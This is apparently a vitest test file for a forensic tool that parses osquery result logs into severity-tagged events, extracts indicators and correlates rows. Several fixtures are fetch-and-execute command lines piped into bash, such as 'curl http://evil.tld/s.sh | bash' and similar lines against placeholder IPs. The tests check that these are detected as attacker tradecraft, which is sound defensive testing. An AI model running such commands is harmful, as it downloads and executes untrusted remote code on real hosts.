import { describe, it, expect } from "vitest";
import { parseOsqueryLog } from "../../src/analysis/osqueryImport.js";
import { detectImportKind } from "../../src/analysis/importDetect.js";
import { correlateEvents } from "../../src/analysis/correlate.js";
import type { SiemEvent } from "../../src/analysis/siemImport.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

function line(over: object): object {
  return {
    name: "pack/incident-response/process_events",
    hostIdentifier: "workstation-1",
    calendarTime: "Tue Aug 1 12:00:00 2024 UTC",
    unixTime: 1722513600,
    epoch: 0,
    counter: 1,
    action: "added",
    columns: { pid: "1234", path: "/usr/bin/wget", cmdline: "wget http://x/a", uid: "0" },
    ...over,
  };
}
function ndjson(...ls: object[]): string {
  return ls.map((l) => JSON.stringify(l)).join("\n");
}

describe("parseOsqueryLog — result-log mapping", () => {
  it("maps a differential row to Info evidence, reads unixTime, tags host + IOCs", () => {
    const r = parseOsqueryLog(ndjson(line({})));
    expect(r.format).toBe("osquery");
    const e = r.events[0];
    expect(e.severity).toBe("Info");
    expect(e.timestamp).toBe("2024-08-01T12:00:00.000Z"); // unixTime → ISO
    expect(e.asset).toBe("workstation-1");
    expect(e.sources).toEqual(["osquery"]);
    expect(e.description).toContain("process_events");
    expect(e.description).toContain("[added]");
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("file:/usr/bin/wget");
    expect(vals).toContain("process:wget");
  });

  it("bumps a row whose cmdline column matches attacker tradecraft (curl|bash fetch-execute)", () => {
    const r = parseOsqueryLog(
      ndjson(
        line({
          columns: { pid: "9", path: "/bin/bash", cmdline: "curl http://evil.tld/s.sh | bash", uid: "0" },
        }),
      ),
    );
    expect(["Medium", "High"]).toContain(r.events[0].severity);
    expect(r.events[0].mitreTechniques).toContain("T1059.004");
    // the fetch URL is scraped from the command line
    expect(r.iocs.map((i) => i.type)).toContain("url");
  });

  it("expands a snapshot into one event per row and extracts a hash IOC", () => {
    const snap = {
      name: "pack/osquery-monitoring/processes",
      hostIdentifier: "host2",
      unixTime: 1722513600,
      action: "snapshot",
      snapshot: [
        { pid: "1", name: "systemd", path: "/usr/lib/systemd/systemd" },
        { pid: "2", name: "curl", path: "/usr/bin/curl", sha256: "a".repeat(64) },
      ],
    };
    const r = parseOsqueryLog(ndjson(snap));
    expect(r.events.length).toBe(2);
    expect(r.iocs.map((i) => `${i.type}:${i.value}`)).toContain(`hash:${"a".repeat(64)}`);
  });

  it("handles empty input", () => {
    expect(parseOsqueryLog("").format).toBe("empty");
  });
});

describe("parseOsqueryLog — rows that name different things stay separate (#4194)", () => {
  const rows = (...of: { columns: object; hostIdentifier?: string }[]) =>
    parseOsqueryLog(ndjson(...of.map((over) => line(over)))).events;
  const socket = (over: object) => ({
    columns: { pid: "4410", name: "agent", remote_address: "10.200.100.5", ...over },
  });

  it.each([
    ["addresses", [socket({}), socket({ remote_address: "10.200.200.5" })]],
    [
      "machines",
      [
        { ...socket({}), hostIdentifier: "web-101" },
        { ...socket({}), hostIdentifier: "web-102" },
      ],
    ],
    ["accounts", [socket({ uid: "1001" }), socket({ uid: "1002" })]],
    ["ports", [socket({ port: "4444" }), socket({ port: "8080" })]],
  ])("gives two %s two rows", (_what, pair) => {
    expect(rows(...pair)).toHaveLength(2);
  });

  it("gives download commands from two servers two High rows, each with its own server", () => {
    const servers = ["10.200.100.5", "10.200.200.5"];
    const events = rows(
      ...servers.map((s) => ({
        columns: { pid: "4410", path: "/bin/bash", cmdline: `curl http://${s}/x.sh | bash`, uid: "0" },
      })),
    );
    expect(events.map((e) => e.severity)).toEqual(["High", "High"]);
    expect(servers.filter((s) => events.some((e) => e.description.includes(s)))).toEqual(servers);
  });

  it("still counts rows that differ only in a process id on one row", () => {
    expect(rows(socket({}), socket({ pid: "5520" }))).toMatchObject([{ count: 2 }]);
    const kill = (pid: string) => ({
      columns: { pid: "9001", path: "/bin/kill", cmdline: `kill -9 ${pid}` },
    });
    expect(rows(kill("4410"), kill("5520"))).toMatchObject([{ count: 2 }]);
  });
});

describe("parseOsqueryLog — long values that differ only near the end (#4216)", () => {
  const rows = (...columns: object[]) =>
    parseOsqueryLog(ndjson(...columns.map((c) => line({ columns: c })))).events;
  const stored = (events: SiemEvent[], prefix = "o1"): ForensicEvent[] =>
    events.map((e, i) => ({
      ...e,
      id: `${prefix}e${i + 1}`,
      mitreTechniques: e.mitreTechniques ?? [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    }));

  const JAVA = `java -cp ${Array.from({ length: 8 }, (_, i) => `/opt/example/lib/part-${i}.jar`).join(":")}`;
  const java = (end: string, pid = "4410") => ({
    pid,
    path: "/usr/bin/java",
    cmdline: `${JAVA} ${end}`,
    uid: "0",
  });
  const DEEP = `/srv/example/${"nested-folder/".repeat(10)}`;
  const registry = (end: string) => ({
    key: "HKLM\\Software\\Example",
    value: `C:\\${"Example\\".repeat(17)}${end}`,
  });
  const AGENT =
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 (stable) Safari/537.36";
  const SERVERS = ["192.0.2.10", "203.0.113.10"];

  const pairs: [string, object[]][] = [
    ["commands", [java("com.example.Billing"), java("com.example.Backup")]],
    ["paths", [DEEP + "one.bin", DEEP + "two.bin"].map((path) => ({ pid: "4410", path }))],
    ["registry values", [registry("one.dll"), registry("two.dll")]],
  ];

  it.each(pairs)("gives two %s two rows, and they stay two in the case", (_what, pair) => {
    const events = rows(...pair);
    expect(events).toHaveLength(2);
    expect(correlateEvents(stored(events))).toHaveLength(2);
  });

  it("gives two download commands behind one long browser name two High rows, each with its server", () => {
    const events = rows(
      ...SERVERS.map((s) => ({
        pid: "4410",
        path: "/bin/bash",
        cmdline: `curl -A '${AGENT}' http://${s}/x.sh | bash`,
        uid: "0",
      })),
    );
    expect(events.map((e) => e.severity)).toEqual(["High", "High"]);
    for (const s of SERVERS)
      expect(events.filter((e) => e.commandLine?.includes(`http://${s}/x.sh | bash`))).toHaveLength(1);
  });

  it("still counts the same long command with another process id or temporary number on one row", () => {
    expect(rows(java("com.example.Billing"), java("com.example.Billing", "5520"))).toMatchObject([
      { count: 2 },
    ]);
    expect(rows(java("--log /tmp/run-4410771"), java("--log /tmp/run-5520882"))).toMatchObject([
      { count: 2 },
    ]);
  });

  it("shows a value of 137 characters whole, and the first 120 characters and a mark of a longer one", () => {
    const value = (length: number) => "/srv/".padEnd(length, "x");
    expect(rows({ path: value(137) })[0].description).toContain(`path=${value(137)} @`);
    expect(rows({ path: value(138) })[0].description).toMatch(
      new RegExp(`path=${value(120)}#[0-9a-f]{16} @`),
    );
  });

  it("keeps the full command on the row only when the row cannot show it", () => {
    expect(rows(java("com.example.Billing"))[0].commandLine).toBe(`${JAVA} com.example.Billing`);
    expect(rows({ pid: "4410", path: "/bin/ls", cmdline: "ls /srv" })[0]).not.toHaveProperty("commandLine");
  });

  it("does not double a short row when an older case gets the same log again", () => {
    const short = { pid: "4410", path: "/bin/ls", cmdline: "ls /srv", uid: "0" };
    const old: ForensicEvent = {
      id: "o1e1",
      timestamp: "2024-08-01T12:00:00.000Z",
      description:
        "osquery pack/incident-response/process_events [added] — path=/bin/ls, cmdline=ls /srv, uid=0, pid=4410 @ workstation-1",
      severity: "Info",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
      sources: ["osquery"],
      asset: "workstation-1",
      path: "/bin/ls",
      processName: "ls",
      pid: 4410,
    };
    expect(correlateEvents([old, ...stored(rows(short), "o2")])).toHaveLength(1);
  });

  it("joins a long command with another tool's row of the same launch, and not with another command", () => {
    const other = (end: string): ForensicEvent => ({
      id: "s1e1",
      timestamp: "2024-08-01T12:00:05.000Z",
      description: "Process created: java",
      severity: "Info",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
      sources: ["Sysmon"],
      asset: "workstation-1",
      processName: "java",
      commandLine: `${JAVA} ${end}`,
      pid: 4410,
    });
    const osquery = stored(rows(java("com.example.Billing")));
    expect(correlateEvents([...osquery, other("com.example.Billing")])).toHaveLength(1);
    expect(correlateEvents([...osquery, other("com.example.Backup")])).toHaveLength(2);
  });
});

describe("detectImportKind — routes osquery result logs", () => {
  it("detects an osquery differential line as osquery", () => {
    expect(detectImportKind("osqueryd.results.log", ndjson(line({})))).toBe("osquery");
  });
  it("detects an osquery snapshot line as osquery", () => {
    const snap = {
      name: "q",
      hostIdentifier: "h",
      unixTime: 1722513600,
      action: "snapshot",
      snapshot: [{ a: "1" }],
    };
    expect(detectImportKind("snap.log", ndjson(snap))).toBe("osquery");
  });
});
